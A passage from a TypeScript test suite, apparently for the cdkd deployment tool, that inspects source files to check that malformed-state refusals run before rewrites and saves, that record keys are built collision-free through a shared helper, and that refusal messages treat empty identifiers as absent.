      `${ORPHAN} no longer refuses an unreadable per-entry properties bag. \`rewriteValue\` ` +
        `returns a non-object VERBATIM and the result is re-assigned through a bare cast, so ` +
        `the record this command SAVES still carries the map it could not read.`
    ).toBeGreaterThan(-1);
    const derefAt = 'rewriteResourceReferences(';
    const derefIndex = src.indexOf(derefAt);
    expect(
      derefIndex,
      `${ORPHAN} no longer contains \`${derefAt}\`; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    expect(
      refusalAt,
      `${ORPHAN} refuses BELOW \`${derefAt}\`, so the rewrite that carries the unreadable bag ` +
        `into the saved record already ran — go-to-k/cdkd#3018's round-1 defect.`
    ).toBeLessThan(derefIndex);
    expect(
      src,
      `${ORPHAN}'s refusal is no longer an unconditional statement.`
    ).toMatch(/\n\s*refuseMalformedResourcePropertiesForOrphan\(/);
    expect(
      src.slice(Math.max(0, refusalAt - 200), refusalAt),
      `${ORPHAN}'s refusal is gated on a dry-run test. 'cdkd orphan --dry-run' would then print ` +
        `a rewrite audit table the real run refuses — the worst arm of all.`
    ).not.toContain('dryRun');
    const dryRunAt = src.indexOf('if (options.dryRun)');
    expect(
      dryRunAt,
      `${ORPHAN} no longer contains its \`if (options.dryRun)\` return; this fence's anchor is stale.`
    ).toBeGreaterThan(-1);
    expect(
      refusalAt,
      `${ORPHAN} refuses BELOW its dry-run return, so 'cdkd orphan --dry-run' prints a plan over ` +
        `a record the real run refuses — the worst arm of all.`
    ).toBeLessThan(dryRunAt);
    const everyRewrite = [...src.matchAll(/rewriteResourceReferences\(/g)].map((m) => m.index ?? -1);
    expect(
      everyRewrite.length,
      `${ORPHAN} no longer calls rewriteResourceReferences; this fence reads nothing.`
    ).toBeGreaterThanOrEqual(1);
    expect(
      Math.min(...everyRewrite),
      `${ORPHAN} carries the record into a rewrite BEFORE the refusal. A call added above the ` +
        `guard is the same defect one line earlier.`
    ).toBeGreaterThan(refusalAt);
    const call = src.slice(refusalAt, src.indexOf(');', refusalAt));
    expect(
      call,
      `${ORPHAN} no longer passes the orphan set, so the refusal names records this run is ` +
        `DELETING and closes the per-resource way out of a torn record.`
    ).toContain('orphanLogicalIds');
    expect(call).toContain('stackInfo.stackName');
    expect(call).toContain('recordRegion');
    expect(call).not.toContain('targetRegion');
    expect(call).toContain('recovery');
    expect(
      call,
      `${ORPHAN} passes the record's own unvalidated identity; a planted pair names a ` +
        `different, healthy stack in the remedy.`
    ).not.toContain('state.stackName');
  });
});

describe('producerRecordKey is injective over (stack, region) — go-to-k/cdkd#3308', () => {
  const NUL = String.fromCharCode(0);

  it('two DISTINCT records cannot share a key, which a separator cannot promise', () => {
    const a = producerRecordKey(`Evil${NUL}us-east-1`, 'ap-northeast-1');
    const b = producerRecordKey('Evil', `us-east-1${NUL}ap-northeast-1`);
    expect(a).not.toBe(b);
    const naive = (s: string, r: string): string => `${s}${NUL}${r}`;
    expect(
      naive(`Evil${NUL}us-east-1`, 'ap-northeast-1'),
      'precondition: this pair is one a SEPARATOR collides'
    ).toBe(naive('Evil', `us-east-1${NUL}ap-northeast-1`));
  });

  it('a PRINTABLE separator is refused too, not just the NUL one', () => {
    for (const sep of [':', '@', '|', '/', ' ']) {
      const naive = (s: string, r: string): string => `${s}${sep}${r}`;
      const a: [string, string] = [`Evil${sep}us-east-1`, 'ap-northeast-1'];
      const b: [string, string] = ['Evil', `us-east-1${sep}ap-northeast-1`];
      expect(naive(...a), `precondition: ${sep} collides this pair`).toBe(naive(...b));
      expect(
        producerRecordKey(...a),
        `the encoded key collided under the ${sep} spelling`
      ).not.toBe(producerRecordKey(...b));
    }
  });

  it('the SAME record produces the same key, or the dedup stops deduping', () => {
    expect(producerRecordKey('Producer', 'us-east-1')).toBe(
      producerRecordKey('Producer', 'us-east-1')
    );
    expect(producerRecordKey('Producer', 'us-east-1')).not.toBe(
      producerRecordKey('Producer', 'us-west-2')
    );
  });

  const RECORD_KEY_SITES: ReadonlyArray<readonly [string, number]> = [
    ['src/cli/commands/scrub.ts', 5],
    ['src/cli/commands/local-state-loader.ts', 1],
    ['src/state/s3-state-backend/listing.ts', 2],
    ['src/cli/commands/state/show.ts', 1],
    ['src/cli/commands/state-list-tree.ts', 1],
    ['src/cli/commands/rollback.ts', 1],
  ];

  it('ONE spelling: every record-key site calls this helper, for EVERY key it builds', () => {
    const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..', '..');
    for (const [rel, expected] of RECORD_KEY_SITES) {
      const src = rawSource(rel);
      const calls =
        src.split('producerRecordKey(').length -
        1 +
        (src.split('producerCoordinateKey(').length - 1);
      expect(
        calls,
        `${rel} should build all ${expected} of its record keys through the shared helper`
      ).toBeGreaterThanOrEqual(expected);
    }
  });

  it('no record-key site still JOINS two interpolations with a NUL', () => {
    const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..', '..');
    const nulSpellings = [String.fromCharCode(0), String.raw`\u0000`, String.raw`\0`];
    for (const [rel] of RECORD_KEY_SITES) {
      const src = rawSource(rel);
      for (const nul of nulSpellings) {
        const pattern = `}${nul}\${`;
        expect(
          src.includes(pattern),
          `${rel} joins two interpolations with a NUL instead of the shared helper`
        ).toBe(false);
      }
    }
  });

  const NUL_JOINS_THAT_ARE_NOT_RECORD_KEYS: ReadonlyArray<readonly [string, number, string]> = [
    [
      'src/deployment/rollback-executor/recreated-copy-vouch.ts',
      1,
      'the cross-run vouch key `<logicalId>\\0<physicalId>` (go-to-k/cdkd#9741): a process-local, ' +
        'in-memory map cleared at each run start, never a state record key; a logical id holds no NUL',
    ],
    [
      'src/provisioning/providers/s3-vectors/logging.ts',
      1,
      'the post-write logging note key `<region>\\0<vectorBucketName>` (go-to-k/cdkd#8389): a ' +
        'process-local, in-memory map, never a state record key; a region holds no NUL, so it is injective',
    ],
    [
      'src/provisioning/cloud-control/handler-settle.ts',
      3,
      'the NotStabilized re-send budget key `<type>\\0<physicalId>\\0<region>` and its ' +
        'forget prefix (go-to-k/cdkd#8063): a process-local, in-memory map, never a ' +
        'state record key; a type holds no NUL and a region none either, so it is injective',
    ],
    [
      'src/deployment/secret-redaction/fresh-noecho.ts',
      3,
      'maskedOutputKey (four parts since go-to-k/cdkd#3691: a credential-identity ' +
        'fingerprint, JSON and so NUL-free, then stack / region / output key), ' +
        'CROSS_STACK_KEY_SEPARATOR and UNKNOWN_PART_PLACEHOLDER (a ' +
        'SENTINEL, not a separator). LEFT SEPARATED DELIBERATELY, on REACH alone: the ' +
        'identity part cannot carry a NUL, so no collision crosses identities, and within ' +
        'one the collision adds nothing — whoever can forge such a coordinate can aim the ' +
        'real one. (Not on layering: JSON.stringify would encode it with no import; what ' +
        'keeping one spelling in record-keys.ts protects is the reason it is not ' +
        're-spelled here.) See go-to-k/cdkd#3496',
    ],
    ['src/deployment/secret-redaction/cross-stack.ts', 1, 'CROSS_STACK_KEY_SEPARATOR: see the maskedOutputKey row above'],
    ['src/deployment/secret-redaction/positions/skeleton.ts', 1, 'UNKNOWN_PART_PLACEHOLDER (a sentinel): see the maskedOutputKey row above'],
    [
      'src/provisioning/providers/idempotency-token.ts',
      2,
      'the DIGEST input, where the separator is domain separation rather than ' +
        'identity — and injective since go-to-k/cdkd#3496, because the `key` half is ' +
        'now JSON-encoded and JSON escapes a NUL to text, so no component can carry ' +
        'the separator. The memo key on the same file is encoded',
    ],
    [
      'src/deployment/noecho-value-macs.ts',
      5,
      'the KMS MAC MESSAGE (go-to-k/cdkd#6146): domain separation inside a MAC input, ' +
        'never a record key or a lookup. A stack name, region, instance id or parameter ' +
        'name cannot carry a NUL; the value is the last part, so no part can shift into another',
    ],
  ];

  it('every NUL-joined interpolation anywhere in src/ is a record key or accounted for', () => {
    const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..', '..');
    const BACKSLASH = String.fromCharCode(92);
    const U = BACKSLASH + 'u0000';
    const Z = BACKSLASH + '0';
    const needles = [
      '}' + U + '${',
      '}' + Z + '${',
      ".join('" + U + "')",
      ".join('" + Z + "')",
      "= '" + U + "'",
      "= '" + Z + "'",
    ];
    // Count occurrences here: `git grep -c` counts lines, and one line can hold several
    // separators.
    const listed = new Set<string>();
    for (const needle of needles) {
      let out: string;
      try {
        out = execFileSync('git', ['grep', '-l', '-F', '-e', needle, '--', 'src/'], {
          cwd: root,
          encoding: 'utf-8',
        });
      } catch {
        continue;
      }
      for (const f of out.split('\n').filter(Boolean)) listed.add(subjectOf(f));
    }
    const counts = new Map<string, number>();
    for (const rel of listed) {
      const src = rawSource(rel);
      let n = 0;
      for (const needle of needles) n += src.split(needle).length - 1;
      counts.set(rel, n);
    }
    const found = [...counts.keys()].sort();

    expect(
      found.length,
      'the git grep sweep found fewer files than are exempted — check its needles'
    ).toBeGreaterThanOrEqual(NUL_JOINS_THAT_ARE_NOT_RECORD_KEYS.length);

    const accounted = new Set([
      ...RECORD_KEY_SITES.map(([rel]) => rel),
      ...NUL_JOINS_THAT_ARE_NOT_RECORD_KEYS.map(([rel]) => rel),
    ]);
    expect(
      found.filter((f) => !accounted.has(f)),
      'a NUL-joined interpolation pair appeared in a file this fence does not know about. ' +
        'If it identifies a record or a producer coordinate, route it through ' +
        'producerRecordKey / producerCoordinateKey; otherwise add it to ' +
        'NUL_JOINS_THAT_ARE_NOT_RECORD_KEYS with the reason.'
    ).toEqual([]);

    for (const [rel, expectedCount] of NUL_JOINS_THAT_ARE_NOT_RECORD_KEYS) {
      expect(
        counts.get(rel),
        `${rel} is listed with ${expectedCount} non-record NUL occurrences but the tree ` +
          'disagrees. A HIGHER count means a new separator was added here — classify it, and if it ' +
          'identifies a record or a producer coordinate route it through the shared helper. ' +
          'A LOWER one means this entry outlived its code; remove it.'
      ).toBe(expectedCount);
    }
  });

  const TEMPLATE_KEY_EXPRESSIONS: ReadonlyArray<readonly [string, number, string]> = [
    [
      'src/deployment/deploy-engine/update/provision-update.ts',
      1,
      '`${logicalId}.${key}`, a Set of property names one deploy prints and never stores; a ' +
        'logical id holds no `.`, so it is injective',
    ],
    [
      'src/deployment/noecho-value-macs.ts',
      2,
      '`${SENT_TEXT}${name}` and `${UNTRIMMED}${parameter}`; the first half is one constant, ' +
        'whose `:` no parameter name holds',
    ],
    [
      'src/provisioning/cloud-control/handler-settle.ts',
      1,
      'the NotStabilized re-send budget key `<type>\\0<physicalId>\\0<region>` and its ' +
        'forget prefix (go-to-k/cdkd#8063): a process-local, in-memory map, never a ' +
        'state record key; a type holds no NUL and a region none either, so it is injective',
    ],
    [
      'src/provisioning/providers/dynamodb-globaltable/delete.ts',
      1,
      '`${dimension} ${indexName}`, a Set local to one delete that skips a scaling target ' +
        'named twice (go-to-k/cdkd#8894); neither part holds a space, and it is never a ' +
        'state record key',
    ],
    [
      'src/provisioning/empty-struct-refusal.ts',
      1,
      '`${struct}.${member}`, a schema path looked up in the generated, read-only ' +
        'NESTED_REQUIRED table (go-to-k/cdkd#7868, moved here by go-to-k/cdkd#7880); injective, since a schema segment holds ' +
        'no `.`, and never a key anything is stored under',
    ],
    [
      'src/analyzer/replacement-rules/declared-defaults.ts',
      1,
      '`${resourceType}#${key}`, a lookup in the closed, read-only DECLARED_DEFAULTS table ' +
        '(go-to-k/cdkd#9339); a type name holds no `#`, so it is injective, and it is never ' +
        'a state record key',
    ],
    [
      'src/deployment/same-content-versions.ts',
      2,
      '`${logicalId}.${attribute}`, the dotted `Fn::GetAtt` spelling as the key of a map built ' +
        'for one resolve and never stored; a logical id holds no `.`, so it is injective',
    ],
    [
      'src/deployment/getatt-schema-attributes.ts',
      1,
      '`${resourceType}.${attributeName}` membership in the closed, generated ' +
        'SPEC_ATTRIBUTES_OUTSIDE_SCHEMA set (go-to-k/cdkd#8706); a type name holds no `.`, ' +
        'so the first dot splits it',
    ],
    [
      'src/deployment/intrinsic-resolver/getatt-refusals.ts',
      2,
      '`${resourceType}.${attributeName}` membership in the closed, hand-measured ' +
        'PHYSICAL_ID_ATTRIBUTES / CFN_REJECTED_GETATT_ATTRIBUTES sets (go-to-k/cdkd#6242); ' +
        'injective, since a resource type holds no `.`, and only a membership test, never ' +
        'a key anything is stored under',
    ],
    [
      'src/cli/commands/drift/revert-merge.ts',
      3,
      'sets of RENDERED report paths; nothing is SERVED by these, they only ' +
        'deduplicate what is printed',
    ],
    [
      'src/provisioning/undeclared-properties.ts',
      1,
      '`${resourceType}:${key}` membership in the --prefer-sdk-route set, the ' +
        'same lookup property-coverage.ts makes (go-to-k/cdkd#7573): it decides ' +
        'whether a key is refused, never a key anything is stored or served under',
    ],
    [
      'src/provisioning/property-coverage.ts',
      4,
      '`${resourceType}:${property}` membership in the ' +
        '--allow-unsupported-properties set; the property half comes from the ' +
        'GENERATED drop table or the value-routed table, closed sets, or (the unrecognized-key arm) is a ' +
        'template key tested against the same user-supplied set -- a lookup ' +
        'that decides a route, never a key anything is stored or served under',
    ],
    [
      'src/provisioning/provider-registry/report.ts',
      4,
      'Three are the closed-set membership test above (the drop table, the ' +
        'value-routed table, the inert-preference list). The unrecognized-key one is NOT -- its ' +
        'property half is `findUnrecognizedProperties`, i.e. TEMPLATE-declared names, ' +
        'an open set. What holds there is the other half: a collision needs a ' +
        'REGISTERED resourceType that is a `:`-delimited proper prefix of another, ' +
        'and no registered type is a prefix of a registered type',
    ],
    [
      'src/provisioning/providers/sns-topic/shared.ts',
      1,
      '`${protocol}${suffix}`; `normalizeDeliveryStatusProtocol` returns a closed set ' +
        'or the loop continues, and the suffixes are three literals',
    ],
    [
      'src/cli/commands/state-bucket-ownership.ts',
      2,
      '`${prefix}/${stack}/`: the S3 key prefix a stack owns, matched against listed keys; ' +
        'the stack is one key segment, so it holds no `/` and the split is unambiguous',
    ],
    [
      'src/cli/commands/destroy-runner/child-records.ts',
      1,
      '`${parentStackName}~${logicalId}`: the nested child state-key NAME the provider ' +
        'derives the same way (`deriveChildStackName`); a logical id is alphanumeric, so ' +
        'it cannot hold `~` and the split is unambiguous (go-to-k/cdkd#6396)',
    ],
    [
      'src/deployment/intrinsic-resolver/getatt-construct-compute.ts',
      1,
      '`${physicalId}#${attributeName}` in constructAttribute, INSIDE a switch, so the second half is ' +
        'one of five literals at that point; a closed second half is what makes a ' +
        'separator injective here',
    ],
    [
      'src/deployment/recreate-targets/validate.ts',
      1,
      'the same `${resourceType}:${property}` closed-set membership test',
    ],
    [
      'src/local/ecr-puller.ts',
      1,
      '`${ecrRoleArn}|${region}`; NOTHING validates either half -- the ARN is a raw ' +
        '`--ecr-role-arn` flag and `canonicalizeRegion` only lowercases, which an ' +
        'earlier revision of this row got wrong. What holds is PROVENANCE: both are ' +
        'OPERATOR-supplied, a CLI flag and the local AWS config, so a collision ' +
        'needs the operator to type the separator into their own role ARN',
    ],
    [
      'src/synthesis/context-providers/vpc-provider.ts',
      1,
      '`${subnet.type}/${subnet.name}`; the type half is a closed set',
    ],
    [
      'src/utils/proxy-routing-agent.ts',
      1,
      "`${secure ? 'https' : 'http'}|…`; the first half is one of two literals",
    ],
  ];

  /** `git grep -E` is POSIX ERE: `\s` and `\w` match nothing there. */
  const KEY_EXPRESSION_ARMS: ReadonlyArray<readonly [string, string, string]> = [
    [
      'passed to .get/.set/.has/.add/.delete',
      '\\.(get|set|has|add|delete)\\(`[^`]*\\$\\{[^`]*\\$\\{',
      'src/provisioning/property-coverage.ts',
    ],
    [
      'bound to a *Key name',
      '(const|let)[[:space:]]+[[:alnum:]_]*[Kk]ey[[:space:]]*=[[:space:]]*`[^`]*\\$\\{[^`]*\\$\\{',
      'src/local/ecr-puller.ts',
    ],
  ];

  it('every template-literal multi-part key expression in src/ is classified', () => {
    const root = join(dirname(fileURLToPath(import.meta.url)), '..', '..', '..');
    const counts = new Map<string, number>();
    for (const [label, pattern, mustMatch] of KEY_EXPRESSION_ARMS) {
      // No catch: exit 1 means an arm matched nothing, which is a broken pattern, not a clean
      // tree.
      const out = execFileSync('git', ['grep', '-c', '-E', pattern, '--', 'src/'], {
        cwd: root,
        encoding: 'utf-8',
      });
      const armFiles = new Map<string, number>();
      for (const line of out.split('\n').filter(Boolean)) {
        const at = line.lastIndexOf(':');
        armFiles.set(line.slice(0, at), Number(line.slice(at + 1)));
      }
      expect(
        armFiles.has(mustMatch),
        `the "${label}" arm no longer matches ${mustMatch}, so it is seeing nothing`
      ).toBe(true);
      for (const [f, n] of armFiles) counts.set(f, (counts.get(f) ?? 0) + n);
    }

    const classified = new Set(TEMPLATE_KEY_EXPRESSIONS.map(([rel]) => rel));
    expect(
      [...counts.keys()].filter((f) => !classified.has(f)).sort(),
      'a multi-part key built as a template literal appeared in a file this fence does ' +
        'not know about. If it identifies something, route it through injectiveKey — and ' +
        'if you MOVE an existing key, find every reader of the old spelling first ' +
        '(go-to-k/cdkd#3496 broke a prefix scan exactly that way). Otherwise add it to ' +
        'TEMPLATE_KEY_EXPRESSIONS with the reason.'
    ).toEqual([]);

    for (const [rel, expected] of TEMPLATE_KEY_EXPRESSIONS) {
      expect(
        counts.get(rel),
        `${rel} is listed with ${expected} template-literal key expressions but the tree disagrees`
      ).toBe(expected);
    }
  });

  it('the NUL fence would FAIL on the code it replaced', () => {
    const before = 'const key = `${stackName}' + String.raw`\u0000` + '${stateRegion}`;';
    expect(before.includes('}' + String.raw`\u0000` + '${')).toBe(true);
  });
});

describe('a file hosting BOTH a read-only view and a writer refuses per FLOW', () => {
  function matchingCloseBrace(src: string, openAt: number): number {
    expect(src[openAt], 'matchingCloseBrace was not given an opening brace').toBe('{');
    let depth = 0;
    for (let i = openAt; i < src.length; i++) {
      if (src[i] === '{') depth++;
      else if (src[i] === '}' && --depth === 0) return i + 1;
    }
    throw new Error('unbalanced braces in the sliced flow');
  }

  function flow(src: string, anchor: string): string {
    const start = src.indexOf(anchor);
    expect(start, `anchor \`${anchor}\` is stale; this fence is slicing nothing`).toBeGreaterThan(
      -1
    );
    const end = src.indexOf('\n}\n', start);
    expect(end, `no column-zero close after \`${anchor}\``).toBeGreaterThan(start);
    return src.slice(start, end);
  }

  it('src/cli/commands/state.ts — refresh-observed refuses both shapes before it reads either', () => {
    const src = stateSourceRelPaths().map(code).join('\n');
    expect(src, 'the state sources were not read').toContain('function createStateCommand(');
    const body = flow(src, 'async function refreshObservedForStack(');

    expect(body, 'refreshObservedForStack no longer calls saveState').toContain('saveState(');

    const bagRefusal = body.indexOf('refuseMalformedState(');
    const entryRefusal = body.indexOf('refuseMalformedResourceEntries(');
    expect(bagRefusal, 'refreshObservedForStack no longer refuses a malformed BAG').toBeGreaterThan(
      -1
    );
    expect(
      entryRefusal,
      'refreshObservedForStack no longer refuses an unreadable ENTRY, which `refuseMalformedState` ' +
        'does not cover: it tests the bag, so `{"R": null}` passes it.'
    ).toBeGreaterThan(-1);

    const walk = body.indexOf('Object.entries(state.resources');
    const dryRun = body.indexOf('if (opts.dryRun)');
    expect(walk, "refreshObservedForStack's bag walk moved; this anchor is stale").toBeGreaterThan(
      -1
    );
    expect(dryRun, "refreshObservedForStack's dry-run branch moved").toBeGreaterThan(-1);
    expect(Math.max(bagRefusal, entryRefusal)).toBeLessThan(walk);
    expect(Math.max(bagRefusal, entryRefusal)).toBeLessThan(dryRun);

    for (const repair of [
      'repairMalformedResourcesForReadOnly',
      'repairMalformedResourceEntriesForReadOnly',
    ]) {
      expect(
        body.includes(repair),
        `refreshObservedForStack calls ${repair} but persists the record.`
      ).toBe(false);
    }
    for (const site of ['export async function printStackResources(', 'function repairRecordForTextRender(']) {
      expect(
        flow(src, site).match(/repairMalformedResourcesForReadOnly\(/g) ?? [],
        `${site} no longer CALLS the read-only repair; if this view stopped needing it, ` +
          'state.ts is no longer mixed and belongs in REFUSE above.'
      ).toHaveLength(1);
    }
    expect(src.match(/saveState\(/g) ?? []).toHaveLength(2);
    expect(body.match(/saveState\(/g) ?? []).toHaveLength(1);
    const orphanBody = flow(src, 'async function stateOrphanResources(');
    expect(orphanBody.match(/saveState\(/g) ?? []).toHaveLength(1);
    const orphanSave = orphanBody.indexOf('saveState(');
    for (const refusal of [
      'refuseMalformedState(',
      'refuseMalformedOutputs(',
      'refuseMalformedResourceEntriesForOrphan(',
      'refuseMalformedResourcePropertiesForOrphan(',
      'refuseMalformedResourceAttributesForOrphan(',
      'refuseMalformedOrphansForOrphan(',
    ]) {
      const at = orphanBody.indexOf(refusal);
      expect(at, `stateOrphanResources no longer calls ${refusal}`).toBeGreaterThan(-1);
      expect(at).toBeLessThan(orphanSave);
    }
    for (const repair of [
      'repairMalformedResourcesForReadOnly',
      'repairMalformedResourceEntriesForReadOnly',
    ]) {
      expect(orphanBody.includes(repair), `stateOrphanResources calls ${repair}`).toBe(false);
    }
  });

  it('src/cli/commands/drift.ts — the mode decides, and the decision is made beside the flags', () => {
    const src = [
      'src/cli/commands/drift.ts',
      ...readdirSync(join(repoRoot, 'src/cli/commands/drift'), { recursive: true, encoding: 'utf8' })
        .filter((f) => f.endsWith('.ts'))
        .sort()
        .map((f) => `src/cli/commands/drift/${f}`),
    ]
      .map(code)
      .join('\n');
    const body = flow(src, 'async function runDriftForStack(');

    expect(body).toContain('refuseMalformedState(');
    expect(body).toContain('refuseMalformedResourceEntries(');
    expect(body).toContain('repairMalformedResourcesForReadOnly(');
    expect(body).toContain('repairMalformedResourceEntriesForReadOnly(');

    const walk = body.indexOf('Object.entries(state.resources');
    expect(walk, "runDriftForStack's bag walk moved; this anchor is stale").toBeGreaterThan(-1);
    for (const call of [
      'refuseMalformedState(',
      'refuseMalformedResourceEntries(',
      'repairMalformedResourcesForReadOnly(',
      'repairMalformedResourceEntriesForReadOnly(',
    ]) {
      const at = body.indexOf(call);
      expect(at, `${call} is no longer in runDriftForStack`).toBeGreaterThan(-1);
      expect(at, `${call} now runs AFTER this flow's first bag walk`).toBeLessThan(walk);
    }

    const ifAt = body.indexOf("if (malformedRecordMode === 'refuse') {");
    expect(ifAt, 'runDriftForStack no longer branches on the mode it is passed').toBeGreaterThan(
      -1
    );
    const refuseClose = matchingCloseBrace(body, body.indexOf('{', ifAt));
    expect(
      body.slice(refuseClose - 1).startsWith('} else {'),
      "the refuse arm's own closing brace is no longer followed by its else"
    ).toBe(true);
    const elseAt = refuseClose - 1;
    const refuseArm = body.slice(ifAt, elseAt);
    const repairArm = body.slice(elseAt, matchingCloseBrace(body, body.indexOf('{', elseAt)));
    function occurrences(haystack: string, needle: string): number {
      return haystack.split(needle).length - 1;
    }
    for (const [arm, other, call] of [
      [refuseArm, repairArm, 'refuseMalformedState('],
      [refuseArm, repairArm, 'refuseMalformedResourceEntries('],
      [repairArm, refuseArm, 'repairMalformedResourcesForReadOnly('],
      [repairArm, refuseArm, 'repairMalformedResourceEntriesForReadOnly('],
    ] as const) {
      expect(arm, `${call} is no longer inside its own arm`).toContain(call);
      expect(other, `${call} leaked into the other arm`).not.toContain(call);
      expect(
        occurrences(body, call),
        `${call} appears more than once in runDriftForStack, so one copy runs in BOTH modes`
      ).toBe(1);
      expect(
        occurrences(src, call),
        `${call} appears outside runDriftForStack's own arm in the drift modules`
      ).toBe(1);
    }

    const flat = src.replace(/\s+/g, ' ');
    expect(
      flat,
      'the drift mode no longer decides refuse-vs-repair from --accept / --revert, so a ' +
        'write-capable run can reach the read-only repair.'
    ).toContain("options.accept || options.revert ? 'refuse' : 'repair'");

    for (const writer of ['async function runAccept(', 'async function runRevert(']) {
      expect(
        flow(src, writer)
          .replace(/\s+/g, ' ')
          .match(/\{ \.\.\.report\.state\.resources \}/g) ?? [],
        `${writer} no longer rebuilds the bag by spreading it, so the laundering reasoning ` +
          'above has to be re-derived for that writer'
      ).toHaveLength(1);
    }

    expect(
      body.includes('saveState('),
      'runDriftForStack now writes state, so its REPAIR arm can launder a malformed record.'
    ).toBe(false);
    expect(src.match(/saveState\(/g) ?? []).toHaveLength(4);
    // Writes only a record it reordered, so a malformed bag, which has none, is never written back.
    expect(flow(src, 'async function saveAwsOrder(')).toContain('saveState(');
    expect(src.match(/saveAwsOrder\(/g) ?? []).toHaveLength(2);
    expect(flow(src, 'async function runRevert(')).toContain('saveAwsOrder(');
    expect(flow(src, 'async function writeAheadRevertAttestations(')).toContain('saveState(');
    expect(src.match(/writeAheadRevertAttestations\(/g) ?? []).toHaveLength(2);
    expect(flow(src, 'async function runRevert(')).toContain('writeAheadRevertAttestations(');
    for (const writer of ['async function runAccept(', 'async function runRevert(']) {
      expect(
        flow(src, writer).match(/saveState\(/g) ?? [],
        `${writer} no longer holds exactly one saveState, so a write may have moved out of it`
      ).toHaveLength(1);
    }

    const gateAt = src.indexOf('if (!options.accept && !options.revert) {');
    expect(gateAt, 'plain `cdkd drift` is no longer gated before the writers').toBeGreaterThan(-1);
    const gateBody = src.slice(gateAt, matchingCloseBrace(src, src.indexOf('{', gateAt)));
    const gateStatements = gateBody
      .slice(gateBody.indexOf('{') + 1, gateBody.lastIndexOf('}'))
      .split('\n')
      .map((line) => line.trim())
      .filter(Boolean);
    expect(
      gateStatements[gateStatements.length - 1],
      'the detection-only gate no longer ENDS by returning, so a non-drifted run falls through'
    ).toBe('return;');
    const selectorAt = src.indexOf('if (options.accept) {');
    expect(selectorAt, 'the writers are no longer selected by options.accept').toBeGreaterThan(-1);
    const acceptAt = src.indexOf('await runAccept(');
    const revertAt = src.indexOf('await revertAndMarkParents(');
    const selectorClose = matchingCloseBrace(src, src.indexOf('{', selectorAt));
    expect(src.slice(selectorClose - 1).startsWith('} else {'), 'the writer selector lost its else').toBe(
      true
    );
    const acceptArm = src.slice(selectorAt, selectorClose - 1);
    const revertArm = src.slice(selectorClose - 1, matchingCloseBrace(src, src.indexOf('{', selectorClose - 1)));
    expect(acceptArm, 'runAccept left the accept arm').toContain('await runAccept(');
    expect(acceptArm, 'runRevert leaked into the accept arm').not.toContain('await revertAndMarkParents(');
    expect(revertArm, 'runRevert left the else arm').toContain('await revertAndMarkParents(');
    expect(revertArm, 'runAccept leaked into the else arm').not.toContain('await runAccept(');
    expect(src.match(/await runAccept\(/g) ?? []).toHaveLength(1);
    expect(src.match(/await runRevert\(/g) ?? []).toHaveLength(1);
    const gateEnd = matchingCloseBrace(src, src.indexOf('{', gateAt));
    expect(acceptAt, 'runAccept moved INSIDE the detection-only gate').toBeGreaterThan(gateEnd);
    expect(revertAt, 'runRevert moved INSIDE the detection-only gate').toBeGreaterThan(gateEnd);
  });
});

describe("an empty identifier is ABSENT, not <unrenderable> (go-to-k/cdkd#3520)", () => {
  const BUILDERS: ReadonlyArray<
    readonly [string, (s: string | undefined, r: string | undefined) => string]
  > = [
    [
      'malformedOrphanRecordsRefusalMessage',
      (s, r) => malformedOrphanRecordsRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedOrphanRecordsForDestroyRefusalMessage',
      (s, r) => malformedOrphanRecordsForDestroyRefusalMessage(s, r, ['A']),
    ],
    ['malformedStateRefusalMessage', (s, r) => malformedStateRefusalMessage(s as string, r as string)],
    [
      'malformedDeployResourcesRefusalMessage',
      (s, r) => malformedDeployResourcesRefusalMessage(s as string, r as string),
    ],
    ['malformedResourcesWarning', (s, r) => malformedResourcesWarning(s as string, r)],
    [
      'malformedResourcePropertiesRefusalMessage',
      (s, r) => malformedResourcePropertiesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedResourcePropertiesWarning',
      (s, r) => malformedResourcePropertiesWarning(s, r, ['A']),
    ],
    [
      'malformedOrphanResourcePropertiesRefusalMessage',
      (s, r) => malformedOrphanResourcePropertiesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedDriftResourcePropertiesRefusalMessage',
      (s, r) => malformedDriftResourcePropertiesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedDriftResourcePropertiesWarning',
      (s, r) => malformedDriftResourcePropertiesWarning(s, r, ['A']),
    ],
    [
      'malformedExportResourcesRefusalMessage',
      (s, r) => malformedExportResourcesRefusalMessage(s as string, r),
    ],
    [
      'malformedExportResourcePropertiesRefusalMessage',
      (s, r) => malformedExportResourcePropertiesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedExportNamesWarning',
      (s, r) => malformedExportNamesWarning(s as string, r as string),
    ],
    [
      'malformedNestedChildOutputsRefusalMessage',
      (s, r) => malformedNestedChildOutputsRefusalMessage(s as string, r as string),
    ],
    [
      'malformedOrphanRecordsWarning',
      (s, r) => malformedOrphanRecordsWarning(s as string, r as string, ['A'], false),
    ],
    [
      'malformedOrphanRowsKeptWarning',
      (s, r) => malformedOrphanRowsKeptWarning(s as string, r as string, ['A']),
    ],
    [
      'malformedResourceEntriesRefusalMessage',
      (s, r) => malformedResourceEntriesRefusalMessage(s as string, r as string, ['A']),
    ],
    [
      'malformedResourceEntriesWarning',
      (s, r) => malformedResourceEntriesWarning(s as string, r as string, ['A']),
    ],
    [
      'malformedDeployResourceEntriesRefusalMessage',
      (s, r) => malformedDeployResourceEntriesRefusalMessage(s, r, ['A']),
    ],
    [
      'malformedDestroyResourceEntriesRefusalMessage',
      (s, r) => malformedDestroyResourceEntriesRefusalMessage(s as string, r as string, ['A']),
    ],
    [
      'malformedDestroyResourcePropertiesRefusalMessage',
      (s, r) => malformedDestroyResourcePropertiesRefusalMessage(s as string, r as string, ['A']),
    ],
    [
      'unaddressableUpdateRefusalMessage',
      (s, r) => unaddressableUpdateRefusalMessage(s as string, r as string, 'A', 'AWS::S3::Bucket'),
    ],
    [
      'malformedScrubResourceEntriesRefusalMessage',
      (s, r) => malformedScrubResourceEntriesRefusalMessage(s as string, r as string, ['A']),
    ],
    [
      'malformedImportUnrepairedEntriesRefusalMessage',
      (s, r) => malformedImportUnrepairedEntriesRefusalMessage(s as string, r as string, ['A']),
    ],
    [
      'malformedLocalResourcesWarning',
      (s, r) => malformedLocalResourcesWarning(s as string, r as string),
    ],
    [
      'malformedLocalResourceEntriesWarning',
